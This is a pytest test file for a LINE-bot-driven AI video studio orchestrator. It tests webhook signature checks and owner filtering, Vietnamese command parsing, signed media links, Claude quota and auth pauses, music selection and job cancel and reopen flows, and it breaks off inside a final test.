import base64
import hashlib
import hmac
import json
import re
import shutil
from pathlib import Path

import pytest

from services.notify import line_api
from services.edge import media
from services.notify.commands import parse_postback, parse_text
from services.orchestrator.runner import ClaudeResult, Runner, resume_time, stage_prompt
from services.orchestrator.store import Store
from libs.platform import PROJECT_ROOT
from services.orchestrator import checkpoint
from services.orchestrator import job as jobcli

JOB0001 = PROJECT_ROOT / "tests" / "golden" / "0001"


def _from0001(name: str) -> Path:
    """A file of job 0001 as RELEASED (complete): 0001 is a real job that may be half-way through a draft (services/orchestrator/releases.py)
    — its latest releases/v<n>/ snapshot first, then the working folder."""
    for base in [*sorted((JOB0001 / "releases").glob("v*"), key=lambda d: int(d.name[1:] or 0), reverse=True), JOB0001]:
        if (base / name).exists():
            return base / name
    return JOB0001 / name
def _copy0001(dst: Path) -> None:
    """Job 0001 as released (complete), without the heavy / bookkeeping folders."""
    rel = sorted((JOB0001 / "releases").glob("v*"), key=lambda d: int(d.name[1:] or 0), reverse=True)
    shutil.copytree(rel[0] if rel else JOB0001, dst,
                    ignore=shutil.ignore_patterns("history", "images", "build", "releases", "versions", "release.json"))


needs_0001 = pytest.mark.skipif(not (JOB0001 / "render_report.json").is_file(), reason="needs real job 0001 assets")


@pytest.fixture(autouse=True)
def _music_library(tmp_path: Path, monkeypatch):
    """Tests never read the real library/music/: each test gets tmp_path/music."""
    monkeypatch.setenv("STUDIO_MUSIC_DIR", str(tmp_path / "music"))


def test_signature():
    body = b'{"events":[]}'
    sig = base64.b64encode(hmac.new(b"s3cret", body, hashlib.sha256).digest()).decode()
    assert line_api.verify_signature("s3cret", body, sig)
    assert not line_api.verify_signature("s3cret", body + b" ", sig)
    assert not line_api.verify_signature("", body, sig)


@pytest.mark.parametrize(("text", "name", "job", "args"), [
    ("video Đêm nay não làm gì? | Gen Z | 45", "video", None, {"topic": "Đêm nay não làm gì?", "audience": "Gen Z", "duration": 45}),
    ("video Mẹo ngủ ngon", "video", None, {"topic": "Mẹo ngủ ngon"}),
    ("status", "status", None, {}),
    ("status #2", "status", "0002", {}),
    ("resume #0002", "resume", "0002", {}),
    ("hủy 3", "cancel", "0003", {}),
    ("duyệt #0002", "approve", "0002", {}),
    ("sửa #0002 hook mạnh hơn nữa", "feedback", "0002", {"text": "hook mạnh hơn nữa"}),
    ("xin chào", "unknown", None, {"text": "xin chào"}),
])
def test_parse_text(text, name, job, args):
    c = parse_text(text)
    assert (c.name, c.job) == (name, job) and all(c.args.get(k) == v for k, v in args.items())


def test_parse_bad_duration_and_postback():
    assert parse_text("video x | y | 999").name == "help"
    c = parse_postback("action=pick&job=0002&angle=a2")
    assert (c.name, c.job, c.args) == ("pick", "0002", {"angle": "a2"})


def test_media_sign_and_resolve(tmp_path: Path, monkeypatch):
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    (tmp_path / "0002" / "qa").mkdir(parents=True)
    (tmp_path / "0002" / "qa" / "hook.jpg").write_bytes(b"x")
    url = media.sign("https://x.ngrok-free.app", "k", "0002", "qa/hook.jpg", ttl_s=60, now=1000)
    q = dict(p.split("=") for p in url.split("?")[1].split("&"))
    assert media.resolve("k", "0002", "qa/hook.jpg", q["exp"], q["sig"], now=1001)
    assert media.resolve("k", "0002", "qa/hook.jpg", q["exp"], q["sig"], now=2000) is None      # expired
    assert media.resolve("other", "0002", "qa/hook.jpg", q["exp"], q["sig"], now=1001) is None  # wrong key
    assert media.resolve("k", "0002", "../0002/qa/hook.jpg", q["exp"], q["sig"], now=1001) is None


def test_resume_time_parses_reset_hour():
    import datetime as dt
    from zoneinfo import ZoneInfo
    cfg = {"limits": {"timezone": "Asia/Ho_Chi_Minh", "resume_time": "08:00"}}
    now = dt.datetime(2026, 11, 13, 10, 0, tzinfo=ZoneInfo("Asia/Ho_Chi_Minh"))
    t = dt.datetime.fromtimestamp(resume_time("limit reached, resets 3pm", cfg, now), ZoneInfo("Asia/Ho_Chi_Minh"))
    assert (t.day, t.hour, t.minute) == (13, 15, 5)
    t2 = dt.datetime.fromtimestamp(resume_time("", cfg, now), ZoneInfo("Asia/Ho_Chi_Minh"))
    assert (t2.day, t2.hour) == (14, 8)


def test_stage_prompt_contains_rules():
    st = {"name": "script", "skill": "skills/directors/script.md", "outputs": ["script"]}
    p = stage_prompt("0002", st, "hook mạnh hơn", ["[BLOCK] Hook dài 7s"])
    assert "KHÔNG ghi checkpoint" in p and "hook mạnh hơn" in p and "Hook dài 7s" in p and "projects/0002/script.json" in p


# ---------- full flow with fake claude + fake scripts (copies real artifacts from job 0001) ----------
STAGE_FILES = {"intake": ["brief.json"], "research": ["research_brief.json"], "proposal": ["proposal.json"],
               "script": ["script.json"], "scene_plan": ["scene_plan.json"], "package": ["captions.md"]}


@needs_0001
def test_runner_end_to_end(tmp_path: Path, monkeypatch):
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    (tmp_path / "0001").mkdir()                            # so the new job gets id 0002
    calls, prompts = [], []

    def fake_claude(prompt: str, _timeout: int) -> ClaudeResult:
        stage = prompt.split("stage `")[1].split("`")[0]
        calls.append(stage)
        prompts.append(prompt)
        for f in STAGE_FILES[stage]:
            data = _from0001(f).read_text(encoding="utf-8")
            if f == "captions.md":                       # 0001's own caption fails caption QA (services/qa/captions.py)
                from tests.qa.test_captions import GOOD
                data = GOOD
            if f == "proposal.json":
                d = json.loads(data); d["approval"] = {"status": "pending"}; data = json.dumps(d, ensure_ascii=False)
            (tmp_path / "0002" / f).write_text(data, encoding="utf-8")
        (tmp_path / "0002" / "line").mkdir(exist_ok=True)
        (tmp_path / "0002" / "line" / f"{stage}.txt").write_text(f"tóm tắt {stage}", encoding="utf-8")
        return ClaudeResult(True, "done")

    def fake_script(args, _log) -> int:
        job = tmp_path / "0002"
        if args[0].endswith("assets.sh"):
            shutil.copytree(_from0001("assets"), job / "assets", dirs_exist_ok=True)
            shutil.copy(_from0001("asset_manifest.json"), job / "asset_manifest.json")
        elif "services.media.edit" in args:
            shutil.copy(_from0001("edit_decisions.json"), job / "edit_decisions.json")
        elif args[0].endswith("render.sh"):
            for f in ("final.mp4", "render_report.json"):
                shutil.copy(_from0001(f), job / f)
            shutil.copytree(_from0001("qa"), job / "qa", dirs_exist_ok=True)
        return 0

    store = Store(tmp_path / "studio.db")
    line = line_api.LineClient(None)                      # dry run: records messages
    r = Runner(store, line, "https://x.ngrok-free.app", "k", claude=fake_claude, script=fake_script)

    reply = r.handle(parse_text("video Đêm nay khi bạn ngủ, não bạn làm gì?"), "Uowner")
    assert "#0002" in reply and (tmp_path / "0002" / "brief.json").is_file()

    assert r.tick()                                        # intake → research → proposal → wait for angle
    assert calls == ["intake", "research", "proposal"]
    assert store.get("0002")["state"] == "waiting_user"
    made = json.loads((tmp_path / "0002" / "engines.json").read_text(encoding="utf-8"))   # UI: who made each step
    assert {k: v["engine"] for k, v in made.items()} == {"intake": "claude", "research": "claude", "proposal": "claude"}
    assert line.sent[-1]["messages"][0]["type"] == "flex"   # buttons to pick an angle
    assert not r.tick()                                    # waiting: nothing runs, no Claude call

    assert "a1" in r.handle(parse_postback("action=pick&job=0002&angle=a1"), "Uowner")
    assert r.tick()                                        # script(auto QA) → scene_plan(auto) → ask music on LINE
    assert calls[-2:] == ["script", "scene_plan"]
    assert checkpoint.read("0002", "script")["feedback"].startswith("auto:")
    sc, pr = checkpoint.read("0002", "script"), checkpoint.read("0002", "proposal")
    assert (sc["human_approved"], sc["approved_by"]) == (False, "auto")      # auto pass is not a human approval
    assert (pr["human_approved"], pr["approved_by"]) == (True, "human")
    assert store.get("0002")["reason"] == "music_choice"
    assert "do máy chạy" in r.handle(parse_text("sửa #0002 ảnh tối quá"), "Uowner")   # music step: no agent reads notes
    assert store.get("0002")["feedback"] is None
    assert "Chọn nhạc nền" in json.dumps(line.sent[-1], ensure_ascii=False)
    assert "AI tạo nhạc" in r.handle(parse_postback("action=music&job=0002&pick=ai"), "Uowner")
    assert r.tick()                                        # assets → wait contact sheet
    assert store.get("0002")["state"] == "waiting_user"
    assert line.sent[-1]["messages"][0]["type"] == "image"
    reply = r.handle(parse_text("sửa #0002 ảnh tối quá, làm sáng hơn"), "Uowner")   # free text at the contact sheet
    assert "do máy chạy" in reply and "s03,s07" in reply
    assert (store.get("0002")["state"], store.get("0002")["feedback"]) == ("waiting_user", None)

    r.handle(parse_postback("action=approve&job=0002"), "Uowner")
    assert r.tick()                                        # edit → compose(auto) → package → done
    assert store.get("0002")["state"] == "done"
    assert calls[-1] == "package"
    assert "ảnh tối quá" not in prompts[-1]                    # the refused note never reaches the caption prompt
    assert checkpoint.read("0002", "compose")["approved_by"] == "auto"
    assert all(x["status"] == "completed" for x in (checkpoint.read("0002", s) for s in jobcli.stage_names()))
    assert "✅ Job #0002 hoàn thành" in json.dumps(line.sent[-1], ensure_ascii=False)


def test_quota_pauses_job(tmp_path: Path, monkeypatch):
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    store = Store(tmp_path / "studio.db")
    line = line_api.LineClient(None)
    r = Runner(store, line, "https://x", "k", claude=lambda p, t: ClaudeResult(False, "usage limit reached, resets 3pm", quota=True),
               script=lambda a, l: 0)
    r.handle(parse_text("video Chủ đề thử"), "U1")
    r.tick()
    j = store.get("0001")
    assert (j["state"], j["reason"]) == ("paused", "claude_quota") and j["resume_at"]
    assert "hết quota" in json.dumps(line.sent[-1], ensure_ascii=False)
    assert not r.tick()                                    # not runnable until resume_at
    r.handle(parse_text("resume #1"), "U1")
    assert store.get("0001")["state"] == "queued"


def test_webhook_rejects_bad_signature_and_accepts_owner(tmp_path: Path, monkeypatch):
    import importlib
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("LINE_CHANNEL_SECRET", "s3cret")
    monkeypatch.setenv("LINE_OWNER_USER_ID", "Uowner")
    monkeypatch.setenv("LINE_CHANNEL_ACCESS_TOKEN", "")
    monkeypatch.setattr("libs.platform.env.read_dotenv", lambda *a, **k: {})
    from fastapi.testclient import TestClient
    import services.edge.app as appmod
    appmod = importlib.reload(appmod)
    client = TestClient(appmod.app)                     # no `with` → lifespan (runner thread) does not start
    assert client.get("/healthz").json()["line_configured"] is True
    body = json.dumps({"events": [{"type": "message", "replyToken": "r1", "source": {"userId": "Uowner"},
                                   "message": {"type": "text", "text": "help"}},
                                  {"type": "message", "replyToken": "r2", "source": {"userId": "Ustranger"},
                                   "message": {"type": "text", "text": "video spam"}}]}).encode()
    assert client.post("/line/webhook", content=body, headers={"x-line-signature": "bad"}).status_code == 401
    sig = base64.b64encode(hmac.new(b"s3cret", body, hashlib.sha256).digest()).decode()
    assert client.post("/line/webhook", content=body, headers={"x-line-signature": sig}).status_code == 200
    replies = [m for m in appmod.line.sent if m["endpoint"] == "reply"]
    assert len(replies) == 1 and "AI Film Studio" in replies[0]["messages"][0]["text"]   # stranger ignored
    assert client.get("/media/0002/final.mp4?exp=1&sig=x").status_code == 404


def test_resume_adopts_job_made_outside_line(tmp_path: Path, monkeypatch):
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    (tmp_path / "0002").mkdir()
    (tmp_path / "0002" / "brief.json").write_text(json.dumps({"topic": "t", "audience": "a", "duration_s": 60}), encoding="utf-8")
    store = Store(tmp_path / "studio.db")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 0)
    assert "chạy tiếp" in r.handle(parse_text("resume #0002"), "Uowner")
    assert store.get("0002")["state"] == "queued" and store.get("0002")["user_id"] == "Uowner"


def test_auth_error_pauses_with_instructions(tmp_path: Path, monkeypatch):
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    store = Store(tmp_path / "studio.db"); line = line_api.LineClient(None)
    r = Runner(store, line, "https://x", "k", claude=lambda p, t: ClaudeResult(False, "Failed to authenticate", auth=True),
               script=lambda a, l: 0)
    r.handle(parse_text("video Chủ đề thử"), "U1"); r.tick()
    assert store.get("0001")["reason"] == "claude_auth" and "claude auth login" in json.dumps(line.sent[-1], ensure_ascii=False)


def test_webhook_fails_closed_without_owner(tmp_path: Path, monkeypatch):
    import importlib
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("LINE_CHANNEL_SECRET", "s3cret")
    monkeypatch.setenv("LINE_OWNER_USER_ID", "")
    monkeypatch.setenv("LINE_USER_ID", "")
    monkeypatch.setattr("libs.platform.env.read_dotenv", lambda *a, **k: {})   # ignore the real .env
    from fastapi.testclient import TestClient
    import services.edge.app as appmod
    appmod = importlib.reload(appmod)
    body = json.dumps({"events": [{"type": "message", "replyToken": "r", "source": {"userId": "Uanyone"},
                                   "message": {"type": "text", "text": "help"}}]}).encode()
    sig = base64.b64encode(hmac.new(b"s3cret", body, hashlib.sha256).digest()).decode()
    assert TestClient(appmod.app).post("/line/webhook", content=body, headers={"x-line-signature": sig}).status_code == 200
    assert not [m for m in appmod.line.sent if m["endpoint"] == "reply"]


def test_owner_alias_line_user_id(tmp_path: Path, monkeypatch):
    import importlib
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("LINE_OWNER_USER_ID", "")
    monkeypatch.setenv("LINE_USER_ID", "Ualias")
    monkeypatch.setattr("libs.platform.env.read_dotenv", lambda *a, **k: {})
    import services.edge.app as appmod
    assert importlib.reload(appmod).OWNER == "Ualias"


@needs_0001
def test_chat_mode_hands_stages_to_agent(tmp_path: Path, monkeypatch):
    import time as _t
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("STUDIO_CREATIVE_MODE", "chat")
    (tmp_path / "0001").mkdir()
    calls = []
    store = Store(tmp_path / "studio.db"); line = line_api.LineClient(None)
    r = Runner(store, line, "https://x", "k", claude=lambda p, t: calls.append(p) or ClaudeResult(True), script=lambda a, l: 0)
    r.handle(parse_text("video Đêm nay não làm gì?"), "Uowner")
    r.tick()
    j = store.get("0002")
    assert (j["state"], j["stage"]) == ("waiting_agent", "intake") and not calls          # Claude CLI never called
    assert "chờ agent" in json.dumps(line.sent[-1], ensure_ascii=False)
    assert not r.tick()                                                                  # nothing until the agent works

    _t.sleep(1.1)                                                                       # "agent" works in chat:
    checkpoint.write("0002", "intake", "completed", artifacts={"brief": "brief.json"})
    r.tick()                                                                             # picks it up → hands research
    assert store.get("0002")["stage"] == "research" and store.get("0002")["state"] == "waiting_agent"

    _t.sleep(1.1)
    for f in ("research_brief.json",):
        shutil.copy(JOB0001 / f, tmp_path / "0002" / f)
    checkpoint.write("0002", "research", "completed", artifacts={"research_brief": "research_brief.json"})
    r.tick()
    _t.sleep(1.1)
    d = json.loads((JOB0001 / "proposal.json").read_text(encoding="utf-8")); d["approval"] = {"status": "pending"}
    (tmp_path / "0002" / "proposal.json").write_text(json.dumps(d, ensure_ascii=False), encoding="utf-8")
    checkpoint.write("0002", "proposal", "awaiting_human", artifacts={"proposal": "proposal.json"}, gated=True)
    r.tick()                                                                             # proposal → buttons on LINE
    assert store.get("0002")["state"] == "waiting_user" and line.sent[-1]["messages"][0]["type"] == "flex"
    assert not calls


def test_restart_requeues_running_job_and_resumes_assets(tmp_path: Path, monkeypatch):
    from services.orchestrator.runner import recover_interrupted
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    store = Store(tmp_path / "studio.db")
    for jid, state in (("0002", "running"), ("0003", "waiting_user"), ("0004", "waiting_agent")):
        (tmp_path / jid).mkdir()
        store.add(jid, "U1"); store.update(jid, state=state)
    for st in ("intake", "research", "proposal", "script", "scene_plan"):   # 0002 was killed during assets
        checkpoint.write("0002", st, "completed", gated=st in ("proposal", "script", "scene_plan"), human_approved=True)
    (tmp_path / "0002" / "assets" / "music").mkdir(parents=True)         # music was chosen before the crash
    (tmp_path / "0002" / "assets" / "music" / "choice.json").write_text('{"source": "ai"}', encoding="utf-8")
    assert recover_interrupted(store) == ["0002"]
    assert [store.get(j)["state"] for j in ("0002", "0003", "0004")] == ["queued", "waiting_user", "waiting_agent"]
    ran = []
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True),
               script=lambda a, l: ran.append(a) or 1)            # assets.sh fails → we only check it was re-run
    r.tick()
    assert ran and ran[0][:2] == ["./scripts/assets.sh", "0002"]   # resumed at assets, not from intake


def test_lifecycle_notices_on_start_and_stop(tmp_path: Path, monkeypatch):
    import importlib
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("LINE_CHANNEL_SECRET", "s3cret")
    monkeypatch.setenv("LINE_OWNER_USER_ID", "Uowner")
    monkeypatch.setattr("libs.platform.env.read_dotenv", lambda *a, **k: {})
    store = Store(tmp_path / "studio.db")
    (tmp_path / "0002" / "assets" / "images").mkdir(parents=True)
    (tmp_path / "0002" / "scene_plan.json").write_text(json.dumps({"scenes": [
        {"visual_type": "ai_image"}, {"visual_type": "ai_image"}, {"visual_type": "text_card"}]}), encoding="utf-8")
    (tmp_path / "0002" / "assets" / "images" / "s01.png").write_bytes(b"x")
    store.add("0002", "Uowner"); store.update("0002", state="running", stage="assets")
    from fastapi.testclient import TestClient
    import services.edge.app as appmod
    appmod = importlib.reload(appmod)
    appmod.runner.script = lambda a, l: 1                  # keep the runner thread from doing real work
    with TestClient(appmod.app):
        pass                                               # startup + shutdown
    texts = [m["messages"][0]["text"] for m in appmod.line.sent if m["endpoint"] == "push"]
    start = next(t for t in texts if t.startswith("🟢"))
    stop = next(t for t in texts if t.startswith("🔌"))
    assert "#0002" in start and "Đang chạy tiếp" in start
    assert "assets (ảnh 1/2)" in stop and "dev.sh" in stop


def test_no_lifecycle_notice_without_active_jobs(tmp_path: Path, monkeypatch):
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    r = Runner(Store(tmp_path / "studio.db"), line_api.LineClient(None), "https://x", "k",
               claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 0)
    assert r.notify_lifecycle("stop", "Uowner") is False and not r.line.sent


@pytest.mark.parametrize("text,args", [
    ("nhạc #0002", {"pick": "list"}),
    ("nhạc #2 ai", {"pick": "ai"}),
    ("nhac 0002 1", {"pick": "1"}),
    ("nhạc #0002 2 0:45 65", {"pick": "2", "from": "0:45", "length": "65"}),
])
def test_parse_music(text, args):
    c = parse_text(text)
    assert (c.name, c.job, c.args) == ("music", "0002", args)
    assert parse_text("nhạc #0002 abc").name == "help"
    assert parse_postback("action=music&job=0002&pick=1").args == {"pick": "1"}


def test_best_window_skips_quiet_intro():
    from services.catalog.music_suggest import best_window
    db = [-60.0] * 20 + [-20.0] * 70 + [-45.0] * 30          # quiet intro, loud body, soft outro
    start, _ = best_window(db, 65)
    assert 20 <= start <= 25
    assert best_window([-20.0] * 30, 65)[0] == 0              # track shorter than the video
    noisy = [-60.0] * 20 + [-23.46 + i * 1e-6 for i in range(80)]  # flat tone, float noise rising to the end
    assert best_window(noisy, 62)[0] in (20, 21)               # earliest of the equal windows, not the last one


def _tone(path: Path, quiet_s: int, loud_s: int) -> None:
    import subprocess
    path.parent.mkdir(parents=True, exist_ok=True)
    subprocess.run(["ffmpeg", "-v", "error", "-y", "-f", "lavfi", "-i", f"sine=f=440:d={quiet_s + loud_s}",
                    "-af", f"volume='if(lt(t,{quiet_s}),0.01,0.8)':eval=frame", str(path)], check=True)


@pytest.mark.skipif(not shutil.which("ffmpeg"), reason="needs ffmpeg")
def test_music_choice_over_line(tmp_path: Path, monkeypatch):
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    _tone(tmp_path / "music" / "lofi.mp3", 20, 80)
    job = tmp_path / "0002"
    job.mkdir()
    (job / "script.json").write_text(json.dumps({"duration_s": 57.0}), encoding="utf-8")
    store = Store(tmp_path / "studio.db")
    store.add("0002", "U1")
    ran = []
    line = line_api.LineClient(None)
    r = Runner(store, line, "https://x", "k", claude=lambda p, t: ClaudeResult(True),
               script=lambda a, l: ran.append(a) or 1)
    assert r._assets(store.get("0002")) is False              # asks first, runs nothing
    assert not ran and store.get("0002")["reason"] == "music_choice"
    msgs = line.sent[-1]["messages"]
    assert [m["type"] for m in msgs] == ["flex", "audio"]       # buttons + 20 s preview of the suggested cut
    body = json.dumps(msgs[0], ensure_ascii=False)
    assert "lofi.mp3" in body and "gợi ý cắt 0:2" in body       # suggestion skips the 20 s quiet intro
    assert (job / "assets" / "music" / "preview_1.m4a").is_file()

    reply = r.handle(parse_text("nhạc #0002 1 0:30 62"), "U1")
    assert "0:30 → 1:32" in reply and store.get("0002")["state"] == "queued"
    r._assets(store.get("0002"))                              # cut with the chosen range, then assets.sh in file mode
    assert ran[0][4:] == ["services.media.music_cut", "0002", "--src", str(tmp_path / "music" / "lofi.mp3"), "--from", "30.0", "--length", "62.0"]


def test_music_choice_times_out_to_ai(tmp_path: Path, monkeypatch):
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    (tmp_path / "0002").mkdir()
    store = Store(tmp_path / "studio.db")
    store.add("0002", "U1")
    store.update("0002", state="waiting_user", stage="assets", reason="music_choice")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True),
               script=lambda a, l: 1)
    r.lcfg = {**r.lcfg, "music_choice_timeout_s": 0}
    r._music_timeouts()
    assert store.get("0002")["state"] == "queued"
    assert json.loads((tmp_path / "0002" / "assets" / "music" / "choice.json").read_text())["source"] == "ai"


@pytest.mark.skipif(not shutil.which("ffmpeg"), reason="needs ffmpeg")
def test_receive_music_from_line_updates_waiting_job(tmp_path: Path, monkeypatch):
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    _tone(tmp_path / "src" / "a.mp3", 0, 90)
    job = tmp_path / "0002"
    job.mkdir()
    (job / "script.json").write_text(json.dumps({"duration_s": 57.0}), encoding="utf-8")
    store = Store(tmp_path / "studio.db")
    store.add("0002", "U1")
    store.update("0002", state="waiting_user", stage="assets", reason="music_choice")
    line = line_api.LineClient(None)
    r = Runner(store, line, "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 1)

    assert "Chỉ nhận file nhạc" in r.receive_music("file", "anh.jpg", b"x")
    assert "không đọc được" in r.receive_music("file", "rac.mp3", b"not audio")
    assert not (tmp_path / "music" / "rac.mp3").exists()

    reply = r.receive_music("file", "Nhạc Lofi đêm.mp3", (tmp_path / "src" / "a.mp3").read_bytes())
    assert "Nhac_Lofi_dem.mp3" in reply and "#0002" in reply
    assert (tmp_path / "music" / "Nhac_Lofi_dem.mp3").is_file()
    body = json.dumps(line.sent[-1], ensure_ascii=False)
    assert "1. 🎵 Nhac_Lofi_dem.mp3" in body                   # newest upload is option 1
    assert "-2.mp3" in r.receive_music("file", "Nhạc Lofi đêm.mp3", (tmp_path / "src" / "a.mp3").read_bytes())
    assert r.receive_music("audio", None, (tmp_path / "src" / "a.mp3").read_bytes()).count(".m4a") == 1


@pytest.mark.skipif(not shutil.which("ffmpeg"), reason="needs ffmpeg")
def test_receive_music_library_outside_data_dir(tmp_path: Path, monkeypatch):
    """Default layout: library/music/ is NOT under projects/ — receiving a file must not crash."""
    data, lib = tmp_path / "data", tmp_path / "lib"
    monkeypatch.setenv("STUDIO_DATA_DIR", str(data))
    monkeypatch.setenv("STUDIO_MUSIC_DIR", str(lib))
    _tone(tmp_path / "src" / "a.mp3", 0, 90)
    (data / "0002").mkdir(parents=True)
    (data / "0002" / "script.json").write_text(json.dumps({"duration_s": 57.0}), encoding="utf-8")
    store = Store(data / "studio.db")
    store.add("0002", "U1")
    store.update("0002", state="waiting_user", stage="assets", reason="music_choice")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 1)
    reply = r.receive_music("file", "lofi.mp3", (tmp_path / "src" / "a.mp3").read_bytes())
    assert (lib / "lofi.mp3").is_file() and "#0002" in reply


def _running_assets_job(tmp_path: Path, monkeypatch, script, stop=lambda jid: False):
    """Job 0002 with the assets step about to run (music already chosen)."""
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    (tmp_path / "0002" / "assets" / "music").mkdir(parents=True)
    (tmp_path / "0002" / "assets" / "music" / "choice.json").write_text(json.dumps({"source": "ai"}), encoding="utf-8")
    store = Store(tmp_path / "studio.db")
    store.add("0002", "U1")
    store.update("0002", state="running", stage="assets")
    line = line_api.LineClient(None)
    r = Runner(store, line, "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=script, stop=stop)
    return r, store, line


def test_cancel_while_long_step_runs_stops_it_and_stays_cancelled(tmp_path: Path, monkeypatch):
    stopped, seen = [], {}

    def script(args, _log):                                  # user cancels while assets.sh runs; SIGTERM → rc 143
        seen["reply"] = r.handle(parse_text("cancel #0002 ok"), "U1")
        return 143

    r, store, line = _running_assets_job(tmp_path, monkeypatch, script, stop=lambda jid: stopped.append(jid) or True)
    assert r._assets(store.get("0002")) is False
    sent = len(line.sent)                                    # only the "đang tạo…" push, sent before cancel
    assert stopped == ["0002"] and "đã dừng bước assets" in seen["reply"]
    assert store.get("0002")["state"] == "cancelled"         # _fail must not turn it into "failed"
    assert len(line.sent) == sent and "lỗi" not in json.dumps(line.sent, ensure_ascii=False)
    assert store.update("0002", state="queued") is False and store.get("0002")["state"] == "cancelled"
    assert "đã cancelled" in r.handle(parse_text("resume #0002"), "U1")


def test_reopen_a_cancelled_job_only_by_its_own_action(tmp_path: Path, monkeypatch):
    """ADR-0067: the app's `reopen` puts a cancelled job back in the queue; not while its cancelled step still ends or a
    UI task works on it, not a half-made series episode, not a job that was never cancelled. LINE has no such command."""
    from libs.contracts.commands import Command, to_message
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    store = Store(tmp_path / "studio.db")
    store.add("0002", "U1")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True))
    reopen = lambda: r.handle(Command("reopen", job="0002"), "U1")                       # noqa: E731
    assert to_message(Command("reopen", job="0002"))["name"] == "reopen"
    assert "không cần mở lại" in reopen() and store.get("0002")["state"] == "queued"
    store.update("0002", state="cancelled", stage="package", reason="user", feedback="cũ")
    r._stepping.add("0002")
    assert "chưa dừng hẳn" in reopen() and store.get("0002")["state"] == "cancelled"
    r._stepping.clear()
    monkeypatch.setattr(r, "task_jobs", lambda: {"0002"})
    assert "tác vụ" in reopen() and store.get("0002")["state"] == "cancelled"
    monkeypatch.setattr(r, "task_jobs", lambda: set())
    assert "đã cancelled" in r.handle(parse_text("resume #0002"), "U1")                 # LINE / agent: as before
    assert parse_text("mở lại #0002").name != "reopen"
    assert "Đã mở lại" in reopen()
    row = store.get("0002")
    assert (row["state"], row["stage"], row["reason"], row["feedback"]) == ("queued", "package", "manual_resume", None)
    assert [j["job_id"] for j in store.runnable()] == ["0002"]
    store.update("0002", state="cancelled", reason="series_setup_failed")
    assert "không mở lại được" in reopen() and store.get("0002")["state"] == "cancelled"


@needs_0001
def test_cancel_while_step_finishes_normally_does_not_ask_for_approval(tmp_path: Path, monkeypatch):
    def script(args, _log):                                  # step cannot be killed (stop → False) and completes
        r.handle(parse_text("cancel #0002 ok"), "U1")
        shutil.copytree(_from0001("assets"), tmp_path / "0002" / "assets", dirs_exist_ok=True)
        shutil.copy(_from0001("asset_manifest.json"), tmp_path / "0002" / "asset_manifest.json")
        return 0

    r, store, line = _running_assets_job(tmp_path, monkeypatch, script)
    assert r._assets(store.get("0002")) is False
    assert store.get("0002")["state"] == "cancelled"         # not revived as waiting_user
    assert len(line.sent) == 1 and "đang tạo" in line.sent[0]["messages"][0]["text"]   # no contact sheet after cancel
    assert not r.tick()                                      # nothing runnable


def test_commands_for_running_job_are_refused_not_lost(tmp_path: Path, monkeypatch):
    r, store, _line = _running_assets_job(tmp_path, monkeypatch, script=lambda a, l: 0)
    for text in ("sửa #0002 hook mạnh hơn", "duyệt #0002", "resume #0002"):
        assert "đang chạy" in r.handle(parse_text(text), "U1")
    j = store.get("0002")
    assert (j["state"], j["feedback"]) == ("running", None)


def test_webhook_file_message_downloads_music(tmp_path: Path, monkeypatch):
    import importlib
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("LINE_CHANNEL_SECRET", "s3cret")
    monkeypatch.setenv("LINE_OWNER_USER_ID", "Uowner")
    monkeypatch.setenv("LINE_CHANNEL_ACCESS_TOKEN", "")
    monkeypatch.setattr("libs.platform.env.read_dotenv", lambda *a, **k: {})
    from fastapi.testclient import TestClient
    import services.edge.app as appmod
    appmod = importlib.reload(appmod)
    got = []
    monkeypatch.setattr(appmod.line, "content", lambda mid, mx: got.append(mid) or None)
    body = json.dumps({"events": [{"type": "message", "replyToken": "r1", "source": {"userId": "Uowner"},
                                   "message": {"type": "file", "id": "123", "fileName": "a.mp3", "fileSize": 1000}},
                                  {"type": "message", "replyToken": "r2", "source": {"userId": "Uowner"},
                                   "message": {"type": "file", "id": "124", "fileName": "big.mp3", "fileSize": 10 ** 9}}]}).encode()
    sig = base64.b64encode(hmac.new(b"s3cret", body, hashlib.sha256).digest()).decode()
    assert TestClient(appmod.app).post("/line/webhook", content=body, headers={"x-line-signature": sig}).status_code == 200
    replies = [m["messages"][0]["text"] for m in appmod.line.sent if m["endpoint"] == "reply"]
    assert got == ["123"]                                       # oversized file is refused before download
    assert "Không tải được" in replies[0] and "lớn hơn 50 MB" in replies[1]


@needs_0001
@pytest.mark.skipif(not shutil.which("ffmpeg"), reason="needs ffmpeg")
def test_change_music_of_finished_job(tmp_path: Path, monkeypatch):
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    job = tmp_path / "0002"
    _copy0001(job)
